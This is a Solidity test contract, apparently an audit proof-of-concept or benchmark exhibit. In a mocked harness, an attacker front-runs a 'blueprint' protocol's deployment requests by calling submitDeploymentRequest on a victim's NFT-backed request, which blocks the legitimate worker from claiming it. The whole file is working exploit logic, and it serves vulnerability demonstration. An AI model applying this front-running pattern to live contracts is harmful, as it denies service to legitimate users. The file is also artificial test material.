// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant LEGIT_WORKER = address(0xCAFE);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);
        nft.mint(VICTIM, 2);

        bytes32 p1 = bytes32(uint256(0x1111));
        bytes32 p2 = bytes32(uint256(0x2222));
        bytes32 r1 = _createRequest(p1, 1);
        bytes32 r2 = _createRequest(p2, 2);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        assertTrue(okBefore, "legit worker could not claim fresh request before attack");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(p2, r2);

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "claimDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2)
        );
        assertFalse(okAfter, "legit worker still able to claim request after attacker claim");
    }

    function _createRequest(bytes32 projectId, uint256 tokenId) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createAgentWithNFT(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            tokenId
        );
    }
}
